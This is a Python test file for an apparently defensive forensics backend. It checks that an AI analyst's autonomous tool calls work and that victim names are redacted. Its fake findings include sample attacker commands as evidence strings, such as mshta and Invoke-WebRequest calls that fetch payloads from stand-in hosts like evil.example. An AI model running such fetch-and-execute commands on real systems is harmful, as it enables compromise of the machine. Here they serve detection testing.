        return _DummyResponse(
            200,
            {
                "choices": [
                    {
                        "message": {
                            "content": "Confirmed LSA SSP persistence (`evil_ssp.dll`), disguised `MDMP` dump, and `RTCore64.sys` BYOVD driver."
                        }
                    }
                ]
            },
        )

    captured = _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "message": "Audit LSASS and EDR integrity.",
            "autonomous_mode": True,
        },
    )
    assert res.status_code == 200
    parsed = AIChatResponse.model_validate(res.json())
    assert len(parsed.tool_trace) == 1
    trace = parsed.tool_trace[0]
    assert trace.tool_name == "inspect_lsass_and_edr_integrity"
    assert trace.status == "ok"
    assert "1 LSA SSP" in trace.summary
    assert "1 MDMP dumps" in trace.summary
    assert "1 BYOVD" in trace.summary
    assert "1 Sysmon-10" in trace.summary
    assert "1 EDR tamper" in trace.summary

    second_turn_content = captured[1]["json"]["messages"][-1]["content"]
    assert "VictimFrank" not in second_turn_content
    assert r"C:\\Users\\<REDACTED>\\AppData\\Local\\Temp\\cache.tmp" in second_turn_content


def test_autonomous_agent_invokes_inspect_advanced_persistence(monkeypatch):
    from backend.modules import persistence_hunt

    assert "25 safe, read-only" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "inspect_advanced_persistence" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "inspect_advanced_persistence" in ai_analyst.AUTONOMOUS_ANALYZE_DIRECTIVE

    monkeypatch.setattr(
        persistence_hunt,
        "inspect_advanced_persistence",
        lambda: {
            "vectors": {
                "ifeo_silent_exit": [
                    {
                        "severity": "High",
                        "category": "Persistence (IFEO)",
                        "process_name": "sethc.exe",
                        "pid": None,
                        "reason": "IFEO Debugger hijack on sethc.exe.",
                        "evidence": r"C:\Users\VictimHenry\AppData\Local\Temp\backdoor.exe",
                        "mitre_techniques": ["T1546.012"],
                    }
                ],
                "wmi_subscriptions": [
                    {
                        "severity": "High",
                        "category": "Persistence (WMI)",
                        "process_name": "EvilWMI",
                        "pid": None,
                        "reason": "WMI CommandLineEventConsumer detected.",
                        "evidence": r"C:\Users\VictimHenry\AppData\Local\Temp\wmi.exe",
                        "mitre_techniques": ["T1546.003"],
                    }
                ],
            },
            "summary": {
                "total_findings": 2,
                "high_risk_count": 2,
                "vectors_checked": 10,
                "counts_by_vector": {"ifeo_silent_exit": 1, "wmi_subscriptions": 1},
            },
        },
    )

    turn = {"n": 0}

    def handler(url: str, kwargs: Dict[str, Any]):
        turn["n"] += 1
        if turn["n"] == 1:
            return _DummyResponse(
                200,
                {
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {
                                        "tool_call": {
                                            "name": "inspect_advanced_persistence",
                                            "arguments": {},
                                        }
                                    }
                                )
                            }
                        }
                    ]
                },
            )
        return _DummyResponse(
            200,
            {
                "choices": [
                    {
                        "message": {
                            "content": "Confirmed IFEO sethc.exe hijack (T1546.012) and WMI Event Subscription (T1546.003)."
                        }
                    }
                ]
            },
        )

    captured = _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "message": "Run a full advanced persistence hunt.",
            "autonomous_mode": True,
        },
    )
    assert res.status_code == 200
    parsed = AIChatResponse.model_validate(res.json())
    assert len(parsed.tool_trace) == 1
    trace = parsed.tool_trace[0]
    assert trace.tool_name == "inspect_advanced_persistence"
    assert trace.status == "ok"
    assert "10 vectors" in trace.summary
    assert "2 findings" in trace.summary

    second_turn_content = captured[1]["json"]["messages"][-1]["content"]
    assert "VictimHenry" not in second_turn_content
    assert r"C:\\Users\\<REDACTED>\\AppData\\Local\\Temp\\backdoor.exe" in second_turn_content


def test_autonomous_chat_invokes_inspect_deep_artifacts_tool(monkeypatch):
    from backend.modules import deep_artifacts

    assert "inspect_deep_artifacts" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "inspect_deep_artifacts" in ai_analyst.AUTONOMOUS_ANALYZE_DIRECTIVE

    fake_deep = {
        "sources_checked": 20,
        "total_artifacts_collected": 18,
        "total_suspicious_findings": 2,
        "high_risk_count": 2,
        "summary_by_source": {"prefetch": {"status": "ok", "count": 4, "alerts": 1}},
        "findings": [
            {
                "severity": "High",
                "category": "Deep Forensic Artifact",
                "process_name": "rclone.exe",
                "pid": None,
                "reason": "Prefetch evidence of rclone",
                "evidence": r"C:\Users\VictimJack\Downloads\rclone.exe",
                "mitre_techniques": ["T1567"],
            }
        ],
        "suspicious_artifacts": [],
    }
    monkeypatch.setattr(deep_artifacts, "inspect_deep_artifacts", lambda: fake_deep)

    turn = {"n": 0}

    def handler(url: str, kwargs: Dict[str, Any]):
        turn["n"] += 1
        if turn["n"] == 1:
            return _DummyResponse(
                200,
                {
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {"tool_call": {"name": "inspect_deep_artifacts", "arguments": {}}}
                                )
                            }
                        }
                    ]
                },
            )
        return _DummyResponse(
            200,
            {"choices": [{"message": {"content": "Confirmed rclone exfiltration artifact in Prefetch (T1567)."}}]},
        )

    captured = _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "message": "Audit deep forensic artifacts.",
            "autonomous_mode": True,
        },
    )
    assert res.status_code == 200
    parsed = AIChatResponse.model_validate(res.json())
    assert len(parsed.tool_trace) == 1
    assert parsed.tool_trace[0].tool_name == "inspect_deep_artifacts"
    assert parsed.tool_trace[0].status == "ok"
    assert "20 sources" in parsed.tool_trace[0].summary
    assert "2 suspicious findings" in parsed.tool_trace[0].summary

    second_turn = captured[1]["json"]["messages"][-1]["content"]
    assert "VictimJack" not in second_turn
    assert r"C:\\Users\\<REDACTED>\\Downloads\\rclone.exe" in second_turn


def _parse_sse_events(raw_text: str):
    events = []
    for block in raw_text.strip().split("\n\n"):
        ev_name = None
        data_lines = []
        for line in block.splitlines():
            if line.startswith("event:"):
                ev_name = line[6:].strip()
            elif line.startswith("data:"):
                data_lines.append(line[5:].strip())
        if ev_name and data_lines:
            events.append((ev_name, json.loads("\n".join(data_lines))))
    return events


def test_ai_analyze_stream_emits_tool_call_progress_and_honors_excluded_fps(monkeypatch):
    from backend.modules import deep_artifacts

    monkeypatch.setattr(
        deep_artifacts,
        "inspect_deep_artifacts",
        lambda: {
            "sources_checked": 20,
            "total_artifacts_collected": 12,
            "total_suspicious_findings": 1,
            "high_risk_count": 1,
            "findings": [],
            "suspicious_artifacts": [],
        },
    )

    turn = {"n": 0}

    def handler(url: str, kwargs: Dict[str, Any]):
        turn["n"] += 1
        if turn["n"] == 1:
            return _DummyResponse(
                200,
                {
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {"tool_call": {"name": "inspect_deep_artifacts", "arguments": {}}}
                                )
                            }
                        }
                    ]
                },
            )
        return _DummyResponse(
            200,
            {
                "choices": [
                    {
                        "message": {
                            "content": json.dumps(
                                {
                                    "risk_score": 78,
                                    "risk_level": "High",
                                    "executive_summary": "Verified mshta.exe execution via deep artifacts.",
                                    "key_findings": [
                                        {
                                            "title": "[Anomaly] mshta.exe Remote Payload",
                                            "severity": "High",
                                            "explanation": "mshta.exe executed remote HTA.",
                                            "mitre_techniques": ["T1218.005"],
                                        }
                                    ],
                                    "remediation_steps": [
                                        {"action": "Isolate host and investigate mshta.exe.", "command_hint": None}
                                    ],
                                }
                            )
                        }
                    }
                ]
            },
        )

    captured = _patch_httpx_post(monkeypatch, handler)

    triage_payload = {
        "anomaly_scan": {
            "total_processes_inspected": 50,
            "high_risk_count": 2,
            "medium_risk_count": 0,
            "low_risk_count": 0,
            "findings": [
                {
                    "severity": "High",
                    "category": "Credential Theft",
                    "process_name": "msedgewebview2.exe",
                    "pid": 1001,
                    "reason": "Accessed EBWebView",
                    "evidence": r"C:\Users\AnalystBob\AppData\Local\Microsoft\Olk\EBWebView\Default",
                },
                {
                    "severity": "High",
                    "category": "LOLBin Abuse",
                    "process_name": "mshta.exe",
                    "pid": 2002,
                    "reason": "Remote HTA",
                    "evidence": "mshta.exe http://evil.example/a.hta",
                },
            ],
            "persistence_entries": [],
        }
    }
    excluded_fps = [
        {
            "category": "Credential Theft",
            "process_name": "msedgewebview2.exe",
            "evidence": r"C:\Users\AnalystBob\AppData\Local\Microsoft\Olk\EBWebView\Default",
        }
    ]

    res = client.post(
        "/api/v1/ai/analyze/stream",
        json={
            "provider": "openai",
            "api_key": "fake-secret-stream-key",
            "model": "gpt-4o-mini",
            "triage_payload": triage_payload,
            "autonomous_mode": True,
            "excluded_false_positives": excluded_fps,
        },
    )
    assert res.status_code == 200
    assert "text/event-stream" in res.headers.get("content-type", "")
    assert "fake-secret-stream-key" not in res.text

    events = _parse_sse_events(res.text)
    progress_events = [payload for name, payload in events if name == "progress"]
    complete_events = [payload for name, payload in events if name == "complete"]

    assert len(complete_events) == 1
    parsed = AIAnalyzeResponse.model_validate(complete_events[0])
    assert parsed.risk_score == 78
    assert parsed.risk_level == "High"
    assert len(parsed.tool_trace) == 1
    assert parsed.tool_trace[0].tool_name == "inspect_deep_artifacts"

    stage_keys = [p["stage_key"] for p in progress_events]
    assert stage_keys == ["ai_prepare", "ai_connect", "ai_tool_call", "ai_synthesize", "complete"]
    tool_evt = next(p for p in progress_events if p["stage_key"] == "ai_tool_call")
    assert 35 <= tool_evt["percent"] <= 85
    assert "Tool: inspect_deep_artifacts" in tool_evt["detail"]
    assert progress_events[-1]["percent"] == 100

    # Verify excluded_false_positives were filtered from user payload & injected into system prompt
    first_sys = captured[0]["json"]["messages"][0]["content"]
    first_user = captured[0]["json"]["messages"][1]["content"]
    assert "msedgewebview2.exe" not in first_user
    assert "mshta.exe" in first_user
    assert "explicitly marked these 1 findings as False Positive" in first_sys


def test_autonomous_chat_invokes_inspect_surface_and_signatures_tool(monkeypatch):
    from backend.modules import surface_hunt

    assert "25 safe, read-only" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "inspect_surface_and_signatures" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "inspect_surface_and_signatures" in ai_analyst.AUTONOMOUS_ANALYZE_DIRECTIVE
    assert "inspect_network_surface" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "inspect_network_surface" in ai_analyst.AUTONOMOUS_ANALYZE_DIRECTIVE
    assert "inspect_usb_and_devices" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "inspect_usb_and_devices" in ai_analyst.AUTONOMOUS_ANALYZE_DIRECTIVE
    assert "inspect_swiss_artifacts" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "inspect_swiss_artifacts" in ai_analyst.AUTONOMOUS_ANALYZE_DIRECTIVE
    assert "inspect_super_timeline" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "inspect_super_timeline" in ai_analyst.AUTONOMOUS_ANALYZE_DIRECTIVE

    fake_surface = {
        "accounts_and_shares": {"total_users": 5, "custom_shares": []},
        "browser_extensions": {"total_extensions": 4, "extensions": []},
        "windows_services": {"total_services_audited": 90, "suspicious_services": []},
        "staging_signatures": {"files_scanned": 20, "match_count": 1, "matches": []},
        "findings": [
            {
                "severity": "High",
                "category": "Staging Signature Match",
                "process_name": "beacon.exe",
                "pid": None,
                "reason": "YARA-style signature 'CobaltStrike_Beacon' matched",
                "evidence": r"C:\Users\VictimLiam\Downloads\beacon.exe | SHA256: " + ("c" * 64),
                "mitre_techniques": ["T1059", "T1071.001"],
            }
        ],
        "summary": {
            "total_findings": 1,
            "high_risk_count": 1,
            "medium_risk_count": 0,
            "accounts_audited": 5,
            "custom_shares_count": 0,
            "extensions_audited": 4,
            "services_audited": 90,
            "staging_files_scanned": 20,
            "signature_matches": 1,
        },
    }
    monkeypatch.setattr(surface_hunt, "inspect_surface_and_signatures", lambda: fake_surface)

    turn = {"n": 0}

    def handler(url: str, kwargs: Dict[str, Any]):
        turn["n"] += 1
        if turn["n"] == 1:
            return _DummyResponse(
                200,
                {
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {"tool_call": {"name": "inspect_surface_and_signatures", "arguments": {}}}
                                )
                            }
                        }
                    ]
                },
            )
        return _DummyResponse(
            200,
            {"choices": [{"message": {"content": "Confirmed CobaltStrike_Beacon in staging Downloads."}}]},
        )

    captured = _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "message": "Audit local accounts, extensions, ServiceDlls, and staging signatures.",
            "autonomous_mode": True,
        },
    )
    assert res.status_code == 200
    parsed = AIChatResponse.model_validate(res.json())
    assert len(parsed.tool_trace) == 1
    assert parsed.tool_trace[0].tool_name == "inspect_surface_and_signatures"
    assert parsed.tool_trace[0].status == "ok"
    assert "1 findings" in parsed.tool_trace[0].summary
    assert "1 YARA hits" in parsed.tool_trace[0].summary

    second_turn = captured[1]["json"]["messages"][-1]["content"]
    assert "VictimLiam" not in second_turn
    assert r"C:\\Users\\<REDACTED>\\Downloads\\beacon.exe" in second_turn


def test_autonomous_chat_invokes_inspect_network_surface_tool(monkeypatch):
    from backend.modules import network_monitor

    fake_net_surface = {
        "portproxy_rules": [
            {
                "protocol_mode": "v4tov4",
                "rule": "0.0.0.0:8080 -> 10.0.0.5:3389",
                "severity": "High",
                "label": "Hidden PortProxy Pivot",
                "mitre_techniques": ["T1090.001"],
            }
        ],
        "tunnel_adapters": [{"name": "Ligolo0", "is_up": True, "ipv4_addresses": ["10.240.0.2"]}],
        "routes": [{"destination": "0.0.0.0", "netmask": "0.0.0.0", "gateway": "192.168.1.1", "interface": "192.168.1.25", "metric": 25}],
        "arp_neighbors": [],
        "duplicate_mac_alerts": [{"mac": "aa-bb-cc-dd-ee-01", "ips": ["192.168.1.1", "192.168.1.50"]}],
        "remote_listeners": [{"port": 3389, "service": "RDP", "bind_address": "0.0.0.0", "exposure": "All Interfaces", "pid": 400, "process_name": "svchost.exe"}],
        "summary": {
            "portproxy_count": 1,
            "tunnel_adapter_count": 1,
            "route_count": 1,
            "arp_neighbor_count": 0,
            "duplicate_mac_count": 1,
            "remote_listener_count": 1,
            "high_risk_count": 1,
            "medium_risk_count": 3,
        },
    }
    monkeypatch.setattr(network_monitor, "collect_network_surface", lambda: fake_net_surface)

    turn = {"n": 0}

    def handler(url: str, kwargs: Dict[str, Any]):
        turn["n"] += 1
        if turn["n"] == 1:
            return _DummyResponse(
                200,
                {
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {"tool_call": {"name": "inspect_network_surface", "arguments": {}}}
                                )
                            }
                        }
                    ]
                },
            )
        return _DummyResponse(
            200,
            {"choices": [{"message": {"content": "Confirmed hidden PortProxy pivot and Ligolo tunnel adapter."}}]},
        )

    _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "message": "Check for hidden portproxy rules, tunnels, and ARP spoofing.",
            "autonomous_mode": True,
        },
    )
    assert res.status_code == 200
    parsed = AIChatResponse.model_validate(res.json())
    assert len(parsed.tool_trace) == 1
    assert parsed.tool_trace[0].tool_name == "inspect_network_surface"
    assert parsed.tool_trace[0].status == "ok"
    assert "1 PortProxy" in parsed.tool_trace[0].summary
    assert "1 tunnels" in parsed.tool_trace[0].summary
    assert "1 dup-MAC alerts" in parsed.tool_trace[0].summary


def test_autonomous_chat_invokes_inspect_usb_and_devices_tool(monkeypatch):
    from backend.modules import usb_device_audit

    fake_usb = {
        "hours_scanned": 72,
        "attached_devices": [
            {"source": "disk_partition", "drive_letter": "E:", "mountpoint": "E:\\", "fstype": "exFAT", "currently_attached": True}
        ],
        "usb_storage_history": [
            {"friendly_name": "SanDisk Ultra", "serial_id": "4C5300012345", "drive_letters": ["E:"], "currently_attached": True}
        ],
        "pnp_events": [
            {"timestamp": "2026-11-25 12:00:00", "event_id": 400, "action": "device_configured", "is_usb_related": True}
        ],
        "removable_execution_hits": [
            {
                "severity": "High",
                "source": "Prefetch",
                "drive_letter": "E:",
                "path": r"E:\payload.exe",
                "drive_context": r"C:\Users\VictimMaya\Desktop\ref.lnk",
                "mitre_techniques": ["T1091"],
            }
        ],
        "summary": {
            "attached_removable_drives": 1,
            "attached_usb_devices": 1,
            "usb_storage_history_count": 1,
            "pnp_events_count": 1,
            "usb_pnp_events_count": 1,
            "removable_execution_hits_count": 1,
            "high_risk_count": 1,
            "medium_risk_count": 0,
        },
    }
    monkeypatch.setattr(usb_device_audit, "inspect_usb_and_devices", lambda hours=72: fake_usb)

    turn = {"n": 0}

    def handler(url: str, kwargs: Dict[str, Any]):
        turn["n"] += 1
        if turn["n"] == 1:
            return _DummyResponse(
                200,
                {
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {"tool_call": {"name": "inspect_usb_and_devices", "arguments": {"hours": 72}}}
                                )
                            }
                        }
                    ]
                },
            )
        return _DummyResponse(
            200,
            {"choices": [{"message": {"content": "Confirmed attached removable drive E: and T1091 execution hit."}}]},
        )

    captured = _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "message": "Audit attached USB drives, USBSTOR history, and removable-drive execution.",
            "autonomous_mode": True,
        },
    )
    assert res.status_code == 200
    parsed = AIChatResponse.model_validate(res.json())
    assert len(parsed.tool_trace) == 1
    assert parsed.tool_trace[0].tool_name == "inspect_usb_and_devices"
    assert parsed.tool_trace[0].status == "ok"
    assert "1 removable drives" in parsed.tool_trace[0].summary
    assert "1 USBSTOR" in parsed.tool_trace[0].summary
    assert "1 removable exec hits" in parsed.tool_trace[0].summary

    second_turn = captured[1]["json"]["messages"][-1]["content"]
    assert "VictimMaya" not in second_turn
    assert r"C:\\Users\\<REDACTED>\\Desktop\\ref.lnk" in second_turn


def test_autonomous_chat_invokes_inspect_swiss_artifacts_tool(monkeypatch):
    from backend.modules import swiss_artifacts

    fake_swiss = {
        "recycle_bin": {"total_entries": 2, "suspicious_count": 1, "entries": []},
        "psreadline_history": {"files_read": 1, "total_lines_inspected": 40, "high_count": 1, "medium_count": 0, "flagged_commands": []},
        "bam_userassist": {
            "bam_count": 1,
            "userassist_count": 1,
            "bam_access_restricted": False,
            "bam_dam": [
                {
                    "source": "BAM",
                    "path": r"\Device\HarddiskVolume3\Users\VictimOmar\AppData\Local\Temp\dropper.exe",
                    "last_executed_utc": "2026-11-25T12:00:00Z",
                    "is_suspicious": True,
                }
            ],
            "userassist": [],
        },
        "ads_and_magic": {
            "files_scanned": 25,
            "cloud_placeholders_skipped": 0,
            "motw_count": 1,
            "hidden_ads_count": 1,
            "magic_mismatch_count": 1,
            "motw_entries": [],
            "hidden_ads": [],
            "magic_mismatches": [],
        },
        "rmm_traces": {
            "detected_tools": ["AnyDesk"],
            "total_traces": 1,
            "active_or_staging_count": 1,
            "traces": [],
        },
        "summary": {
            "total_findings": 3,
            "high_risk_count": 2,
            "medium_risk_count": 1,
            "recycle_bin_entries": 2,
            "recycle_bin_suspicious": 1,
            "psreadline_flagged": 1,
            "bam_entries": 1,
            "userassist_entries": 1,
            "hidden_ads_count": 1,
            "magic_mismatch_count": 1,
            "rmm_tools_detected": 1,
            "rmm_active_or_staging": 1,
        },
        "findings": [],
    }
    monkeypatch.setattr(swiss_artifacts, "inspect_swiss_artifacts", lambda: fake_swiss)

    turn = {"n": 0}

    def handler(url: str, kwargs: Dict[str, Any]):
        turn["n"] += 1
        if turn["n"] == 1:
            return _DummyResponse(
                200,
                {
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {"tool_call": {"name": "inspect_swiss_artifacts", "arguments": {}}}
                                )
                            }
                        }
                    ]
                },
            )
        return _DummyResponse(
            200,
            {"choices": [{"message": {"content": "Confirmed hidden ADS, PE mismatch, and staging AnyDesk trace."}}]},
        )

    captured = _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "message": "Audit Recycle Bin, PSReadLine, BAM/UserAssist, hidden NTFS ADS, and RMM traces.",
            "autonomous_mode": True,
        },
    )
    assert res.status_code == 200
    parsed = AIChatResponse.model_validate(res.json())
    assert len(parsed.tool_trace) == 1
    assert parsed.tool_trace[0].tool_name == "inspect_swiss_artifacts"
    assert parsed.tool_trace[0].status == "ok"
    assert "3 findings" in parsed.tool_trace[0].summary
    assert "1 hidden ADS" in parsed.tool_trace[0].summary
    assert "1 PE/ELF mismatches" in parsed.tool_trace[0].summary
    assert "1 RMM tools" in parsed.tool_trace[0].summary

    second_turn = captured[1]["json"]["messages"][-1]["content"]
    assert "VictimOmar" not in second_turn
    assert r"HarddiskVolume3\\Users\\<REDACTED>\\AppData\\Local\\Temp\\dropper.exe" in second_turn


def test_autonomous_chat_invokes_inspect_super_timeline_tool(monkeypatch):
    from backend.modules import super_timeline

    fake_timeline = {
        "summary": {
            "total_events": 3,
            "by_source": {"event_log": 1, "usb": 1, "execution": 1, "recycle_bin": 0, "ads_file": 0, "rmm": 0},
            "by_severity": {"Critical": 1, "High": 1, "Medium": 1, "Low": 0, "Info": 0},
            "time_range_start": "2026-11-25T10:00:00Z",
            "time_range_end": "2026-11-25T10:15:00Z",
            "window_hours": 72,
            "sources_failed": [],
        },
        "events": [
            {
                "timestamp": "2026-11-25T10:15:00Z",
                "source": "execution",
                "event_type": "BAM Execution",
                "severity": "High",
                "mitre_id": "T1204",
                "actor": "S-1-5-21-1001",
                "artifact": r"\Device\HarddiskVolume3\Users\VictimLina\Downloads\dropper.exe",
                "summary": "BAM execution: dropper.exe",
            }
        ],
    }
    monkeypatch.setattr(super_timeline, "inspect_super_timeline", lambda hours=72, limit=120: fake_timeline)

    turn = {"n": 0}

    def handler(url: str, kwargs: Dict[str, Any]):
        turn["n"] += 1
        if turn["n"] == 1:
            return _DummyResponse(
                200,
                {
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {"tool_call": {"name": "inspect_super_timeline", "arguments": {"hours": 72, "limit": 100}}}
                                )
                            }
                        }
                    ]
                },
            )
        return _DummyResponse(
            200,
            {"choices": [{"message": {"content": "Reconstructed chronological UTC attack chain across Event Logs, USB, and BAM execution."}}]},
        )

    captured = _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "message": "Build a unified chronological super timeline to correlate the attack chain.",
            "autonomous_mode": True,
        },
    )
    assert res.status_code == 200
    parsed = AIChatResponse.model_validate(res.json())
    assert len(parsed.tool_trace) == 1
    assert parsed.tool_trace[0].tool_name == "inspect_super_timeline"
    assert parsed.tool_trace[0].status == "ok"
    assert "Super Timeline (72h): 3 events (1 Critical, 1 High)" in parsed.tool_trace[0].summary

    second_turn = captured[1]["json"]["messages"][-1]["content"]
    assert "VictimLina" not in second_turn
    assert r"HarddiskVolume3\\Users\\<REDACTED>\\Downloads\\dropper.exe" in second_turn


def test_build_full_scan_context_all_7_sources_and_max_chars_cap():
    many_web_entries = [
        {
            "title": f"News Article {i}",
            "url": f"https://example.com/news/{i}",
            "domain": "example.com",
            "visit_count": 1,
            "timestamp": "2026-11-25T10:00:00Z",
            "browser_name": "Chrome",
            "profile_name": "Default",
            "entry_type": "visit",
        }
        for i in range(2500)
    ]
    many_web_entries.append(
        {
            "title": "invoice_dropper.iso",
            "url": "https://downloads.evil-cdn.example/invoice_dropper.iso",
            "domain": "downloads.evil-cdn.example",
            "visit_count": 1,
            "timestamp": "2026-11-25T10:05:00Z",
            "browser_name": "Edge",
            "profile_name": "Default",
            "entry_type": "download",
        }
    )
    many_timeline_events = [
        {
            "timestamp": f"2026-11-25T09:{i % 60:02d}:00Z",
            "source": "event_log",
            "event_type": "Noise Event",
            "severity": "Info",
            "mitre_id": "",
            "actor": "SYSTEM",
            "artifact": f"item_{i}",
            "summary": f"Routine background event #{i}",
        }
        for i in range(2200)
    ]
    many_timeline_events.append(
        {
            "timestamp": "2026-11-25T10:06:00Z",
            "source": "rmm",
            "event_type": "RMM Staging",
            "severity": "High",
            "mitre_id": "T1219",
            "actor": "alice",
            "artifact": r"C:\Users\alice\Downloads\AnyDesk.exe",
            "summary": "Portable RMM staged in Downloads",
        }
    )

    bundle = {
        "system_info": {
            "os_info": {"hostname": "DFIR-WORKSTATION", "name": "Windows 11 Pro", "version": "10.0.22631", "build": "22631", "architecture": "AMD64", "uptime": "3d 2h"},
            "security_status": {"is_admin": True, "defender_status": "Active", "firewall_status": "Active"},
            "credential_protection": {"lsass_ppl_enabled": True, "credential_guard_enabled": False, "wdigest_cleartext_enabled": False},
            "defender_exclusions": {"paths": [r"C:\Users\alice\Staging"], "processes": ["staging.exe"], "extensions": [".bin"]},
            "user_accounts": [{"username": "Administrator", "is_admin": True, "session_state": "Active", "remote_ip": ""}],
        },
        "signature_check": {
            "total_scanned": 120,
            "valid_signed_count": 118,
            "unsigned_or_invalid_count": 2,
            "files": [
                {"process_names": ["dropper.exe"], "file_path": r"C:\Users\alice\AppData\Local\Temp\dropper.exe", "signature_status": "NotSigned", "signer": "", "is_suspicious": True},
            ],
            "kernel_drivers": [
                {"name": "vuln_drv", "path": r"C:\Users\Public\vuln_drv.sys", "signature_status": "NotSigned", "is_non_standard_path": True, "is_suspicious": True},
            ],
        },
        "anomaly_scan": {
            "total_processes_inspected": 95,
            "high_risk_count": 1,
            "medium_risk_count": 1,
            "low_risk_count": 0,
            "findings": [
                {"severity": "High", "category": "LOLBin", "process_name": "powershell.exe", "pid": 4120, "reason": "Encoded command", "evidence": "powershell -enc AAAA", "mitre_techniques": ["T1059.001"]},
            ],
            "persistence_entries": [
                {"name": "EvilRun", "location": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "command": r"C:\Users\alice\AppData\Roaming\dropper.exe", "is_suspicious": True},
            ],
            "swiss_artifacts": {
                "summary": {"recycle_bin_entries": 1, "recycle_bin_suspicious": 1, "psreadline_flagged": 1, "hidden_ads_count": 1, "magic_mismatch_count": 1, "rmm_tools_detected": 1, "rmm_active_or_staging": 1},
                "psreadline_history": {"flagged_commands": [{"severity": "High", "command": "Invoke-WebRequest http://evil.test/a.ps1"}]},
                "recycle_bin": {"entries": [{"original_path": r"C:\Users\alice\Desktop\loader.exe", "deleted_utc": "2026-11-25T10:02:00Z", "is_suspicious": True, "risk_reason": "Deleted executable"}]},
                "ads_and_magic": {
                    "hidden_ads": [{"path": r"C:\Users\alice\Documents\notes.txt", "stream_name": "payload.exe"}],
                    "magic_mismatches": [{"path": r"C:\Users\alice\Downloads\pic.jpg", "detected_type": "PE32", "extension": ".jpg"}],
                    "motw_entries": [{"path": r"C:\Users\alice\Downloads\invoice_dropper.iso", "zone_id": 3, "host_url": "https://downloads.evil-cdn.example/invoice_dropper.iso", "is_suspicious": True}],
                },
                "rmm_traces": {"detected_tools": ["AnyDesk"], "traces": [{"tool": "AnyDesk", "kind": "staging_portable", "severity": "Medium", "path": r"C:\Users\alice\Downloads\AnyDesk.exe", "is_active_or_staging": True}]},
            },
        },
        "network_monitor": {
            "is_capturing": True,
            "total_records": 5,
            "unique_external_ips": 2,
            "records": [{"process_name": "dropper.exe", "pid": 4120, "remote_ip": "198.51.100.77", "remote_port": 4444, "domain": "c2.evil.example", "status": "ESTABLISHED", "hit_count": 12, "is_external": True, "is_suspicious": True, "suspicious_reasons": ["Suspicious Port"]}],
            "listening_ports": [{"process_name": "AnyDesk.exe", "pid": 5100, "bind_address": "0.0.0.0", "local_port": 7070, "scope": "All Interfaces"}],
            "proxy_dns": {"proxy_enabled": False, "proxy_server": "", "auto_config_url": "", "dns_servers": ["1.1.1.1"], "is_suspicious": False},
        },
        "web_dns_history": {
            "days_scanned": 7,
            "detected_browsers": ["Chrome", "Edge"],
            "entries": many_web_entries,
            "os_dns_logging_enabled": True,
            "dns_logs": [{"timestamp": "2026-11-25T10:05:10Z", "process_name": "dropper.exe", "query_name": "c2.evil.example", "query_results": "198.51.100.77", "source": "DNS-Client"}],
        },
        "event_logs": {
            "hours_scanned": 24,
            "total_events": 42,
            "critical_count": 1,
            "high_count": 2,
            "log_cleared_count": 1,
            "new_service_count": 1,
            "failed_logon_count": 3,
            "rdp_logon_count": 1,
            "suspicious_ps_count": 1,
            "session_and_boot_summary": {"physical_logon_count": 2, "remote_logon_count": 1, "distinct_remote_ips": ["203.0.113.55"], "boot_count": 1, "unexpected_shutdown_count": 1},
            "events": [{"timestamp": "2026-11-25T10:01:00Z", "severity": "Critical", "event_id": 1102, "category": "Log Cleared", "username": "Administrator", "source_ip": "", "summary": "Security audit log cleared"}],
        },
        "usb_devices": {
            "usb_sessions": [{"device_label": "SanDisk Ultra", "serial_id": "4C53000123", "status": "connected_and_removed", "plugged_in_at": "2026-11-25T09:50:00Z", "unplugged_at": "2026-11-25T09:58:00Z"}],
        },
        "super_timeline": {
            "summary": {"total_events": len(many_timeline_events), "window_hours": 72, "by_source": {"event_log": 2200, "rmm": 1}, "by_severity": {"Critical": 0, "High": 1, "Medium": 0}},
            "events": many_timeline_events,
        },
    }

    ctx = ai_analyst.build_full_scan_context(bundle, max_chars=18000)
    assert len(ctx) <= 18000
    assert "DFIR-WORKSTATION" in ctx
    assert "dropper.exe" in ctx
    assert "vuln_drv" in ctx
